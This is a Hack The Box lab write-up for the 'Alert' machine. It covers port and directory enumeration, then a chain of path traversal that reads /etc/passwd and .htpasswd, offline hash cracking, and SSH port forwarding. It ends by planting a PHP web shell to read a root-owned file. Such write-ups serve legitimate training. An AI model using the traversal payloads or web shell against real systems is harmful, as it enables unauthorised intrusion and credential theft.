# Alert — Hack The Box Write-up
![](images/1.png)
**Platform:** Hack The Box
**Machine:** Alert
**Operating System:** Linux
**Difficulty:** Easy

## 1. Introduction

The Alert machine demonstrates how seemingly minor web application weaknesses can be combined to obtain access to sensitive information and eventually reach a higher-privileged account.

The attack path involves several web security concepts, including Markdown rendering, Cross-Site Request Forgery (CSRF), local file disclosure, password cracking, and privilege escalation through a locally running web service.

Rather than relying on a single vulnerability, the challenge requires identifying how the application's different components interact and using that information to move forward.

## 2. Initial Reconnaissance

I began by scanning the target to identify accessible ports and determine which services were running.

### Nmap Scan

```bash
iamwhoiam@stp369:~$ nmap -sC -sV -vv -oA alert_scan 10.10.11.92
```

The scan revealed two open TCP ports:

| Port | Service | Details                 |
| ---- | ------- | ----------------------- |
| 22   | SSH     | OpenSSH 8.2p1           |
| 80   | HTTP    | Apache 2.4.41 on Ubuntu |

The web server redirected requests to the virtual host `alert.htb`, suggesting that the application was configured to use a custom domain.

### Understanding the Nmap Options

- `-sC` — Runs Nmap's default NSE scripts to collect additional service information.
- `-sV` — Attempts to identify the versions of services running on open ports.
- `-vv` — Enables increased verbosity, displaying more scan information.
- `-oA` — Saves the results in normal, XML, and grepable formats.

Saving scan results is useful because they can be reviewed later without having to repeat the scan.

## 3. Configuring the Hosts File

Since the target web application uses the domain `alert.htb`, I added the domain-to-IP mapping to my local hosts file.

```bash
iamwhoiam@stp369:~$ echo "10.10.11.92 alert.htb" | sudo tee -a /etc/hosts
```

I then tested whether the domain resolved correctly:

```bash
iamwhoiam@stp369:~$ ping -c 2 alert.htb
```

With the hostname configured, I could access the application using:

```text
http://alert.htb
```

## 4. Web Application Enumeration

After opening the website, I explored its available functionality.

One interesting feature was a Markdown viewer that accepted uploaded `.md` files and rendered their contents in the browser.

I initially investigated whether the application could be manipulated into reading arbitrary files by changing URL parameters. However, basic directory traversal attempts were blocked by the application's filtering mechanisms.

Instead of spending too much time on a single approach, I continued enumerating the available web directories.

### Directory Enumeration with Gobuster

I used Gobuster to identify additional pages and endpoints.

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://alert.htb -w /usr/share/seclists/Discovery/Web-Content/big.txt -x php -t 25 -o alert_directories.txt
```

The scan identified several interesting paths:

| Endpoint          | Purpose                          |
| ----------------- | -------------------------------- |
| `/contact.php`    | Contact form                     |
| `/messages.php`   | Message-related functionality    |
| `/visualizer.php` | Markdown rendering functionality |

The `messages.php` and `visualizer.php` endpoints were particularly interesting because they appeared to be connected to the application's message-handling and Markdown features.

### Virtual Host Enumeration

I also checked whether the server hosted additional virtual hosts.

```bash
iamwhoiam@stp369:~$ gobuster vhost --append-domain --domain alert.htb -u http://10.10.11.92 -w /usr/share/seclists/Discovery/DNS/namelist.txt -t 50 -o alert_vhosts.txt
```

This revealed another hostname:

```text
statistics.alert.htb
```

The discovered virtual host was protected by HTTP authentication, making it a useful lead for further enumeration.

## 5. Investigating the Contact Form

The contact form provided another possible entry point.

While examining its behavior, I noticed that submitting a message caused the application to interact with externally hosted content. This suggested that a visitor or administrator might load resources associated with submitted content.

To test this behavior in a controlled environment, I prepared a basic HTTP server on my attacking machine.

```bash
iamwhoiam@stp369:~$ python3 -m http.server 8000
```

This allowed me to observe incoming HTTP requests from the application or browser.

## 6. Exploring the CSRF Attack Path

The next stage involved investigating whether the contact form and Markdown functionality could be combined to trigger actions through another user's browser.

Cross-Site Request Forgery (CSRF) occurs when an application accepts an authenticated request without adequately verifying that the request was intentionally initiated by the user.

A browser may automatically attach authentication cookies to requests sent to a website. If the application does not implement suitable CSRF protections, an attacker may be able to cause a victim's browser to submit an unwanted request.

### Testing a Cross-Origin Request

I examined how JavaScript `fetch()` could be used to send a POST request to the application's message endpoint.

An example request structure is:

```html
<script>
fetch('http://alert.htb/messages.php', {
    method: 'POST',
    mode: 'no-cors',
    headers: {
        'Content-Type': 'application/x-www-form-urlencoded'
    },
    body: 'param1=value1&param2=value2'
});
</script>
```

The `no-cors` mode restricts what JavaScript can read from the response. It does not bypass the same-origin policy or guarantee that the request will be accepted by the server.

For a real CSRF test, the endpoint's expected parameters, request method, authentication requirements, and CSRF-token validation must also be understood.

### Cookie Protection

I also considered whether JavaScript could directly retrieve the victim's session cookie.

However, the application's cookies used the `HttpOnly` attribute. This prevents client-side JavaScript from reading those cookies through `document.cookie`.

This is an important security distinction: CSRF does not require an attacker to read a session cookie. A browser can still attach eligible cookies to requests automatically, depending on cookie settings such as `SameSite`, the request context, and browser behavior.

## 7. File Disclosure Through the Messages Endpoint

Further investigation of the messages functionality revealed a file disclosure issue.

The vulnerable endpoint could be manipulated to access files outside its intended directory. This made it possible to investigate sensitive server-side files.

For example, the following requests illustrate the files being tested:

```bash
iamwhoiam@stp369:~$ curl "http://alert.htb/messages.php?file=../../../../../etc/passwd" -o passwd.txt

iamwhoiam@stp369:~$ curl "http://alert.htb/messages.php?file=../../../../../var/www/html/.htpasswd" -o htpasswd.txt
```

The first request attempts to retrieve `/etc/passwd`, while the second targets the web server's `.htpasswd` file.

The `.htpasswd` file was particularly interesting because it could contain usernames and password hashes used to protect web resources.

**Note:** These commands illustrate the file paths from the enumeration notes. The actual vulnerable parameter and traversal depth must be confirmed against the target application's behavior. A direct request may not reproduce a request that depends on a victim's authenticated browser session.

## 8. Cracking the Discovered Password Hash

After obtaining the `.htpasswd` file, I moved on to password analysis.

I used John the Ripper with the RockYou wordlist to check whether the stored password hash could be recovered.

```bash
iamwhoiam@stp369:~$ john --wordlist=/usr/share/wordlists/rockyou.txt htpasswd.txt
```

To display any recovered credentials:

```bash
iamwhoiam@stp369:~$ john --show htpasswd.txt
```

The recovered credentials provided access to the protected `statistics.alert.htb` virtual host.

This demonstrated how a file disclosure vulnerability can expose authentication material that may be reused elsewhere in the same application.

## 9. Investigating the Internal Web Service

After obtaining access to the statistics area, I continued examining the machine for possible privilege escalation paths.

I checked running processes to identify services that were not directly exposed to the network.

```bash
user@alert:~$ ps aux | grep 8080
```

The output indicated that an Apache-related service was running on port `8080` with elevated privileges.

A service running as root is particularly important from a security perspective. If an attacker can influence files or commands processed by that service, the impact may extend beyond the privileges of the currently logged-in user.

## 10. Accessing the Internal Service Through SSH Tunnelling

Because the service was listening locally, I used SSH local port forwarding to access it from my attacking machine.

```bash
iamwhoiam@stp369:~$ ssh -L 8081:localhost:8080 user@alert.htb
```

The forwarding configuration maps:

- Local port `8081` on the attacking machine
- To port `8080` on the target machine
- Through the established SSH connection

After connecting, I could test the internal service through:

```text
http://127.0.0.1:8081
```

This technique is useful when an application is accessible only from the target machine itself and is not exposed directly to the external network.

## 11. Privilege Escalation Through the Writable Web Directory

The final stage involved investigating whether the internal web application's document directory was writable.

The original investigation identified the directory:

```text
/opt/website-monitor/monitors/
```

If the service executes PHP files from this directory and the directory is writable by the compromised account, placing a PHP file there may allow commands to be executed through the web server.

The test PHP file used in the investigation was:

```php
<?php system($_GET['cmd']); ?>
```

The file can be created on the target only if the current account has the required write permissions:

```bash
user@alert:~$ echo '<?php system($_GET["cmd"]); ?>' > /opt/website-monitor/monitors/shell.php
```

After confirming that the file was served by the internal web application, I tested command execution through the forwarded port:

```bash
iamwhoiam@stp369:~$ curl "http://127.0.0.1:8081/shell.php?cmd=cat /root/root.txt"
```
![](images/2.png)

If the PHP file is executed by a root-running web server, the command output may show elevated privileges.

**Important verification:** The presence of a root-owned Apache process alone does not prove that PHP executes as root. Confirm the service's actual execution identity and the permissions on the `monitors` directory. Also verify that the internal service uses that directory as its document root and executes PHP files there.

## 12. Conclusion

The Alert machine demonstrates how multiple weaknesses can combine into a complete compromise.

The key stages of the attack were:

1. Enumerating SSH and HTTP services with Nmap.
2. Discovering application endpoints and virtual hosts.
3. Investigating the Markdown viewer and contact form.
4. Exploring the CSRF attack surface.
5. Identifying a file disclosure vulnerability in the messages functionality.
6. Recovering authentication material from the exposed `.htpasswd` file.
7. Cracking the password hash with John the Ripper.
8. Accessing the protected statistics virtual host.
9. Discovering an internal web service through process enumeration.
10. Using SSH port forwarding to reach the local service.
11. Investigating writable web directories as a possible privilege escalation path.

The most important lesson from this machine is that web vulnerabilities should not always be considered independently. A weakness that initially appears limited in impact can become much more serious when combined with exposed credentials, internal services, and unsafe file permissions.

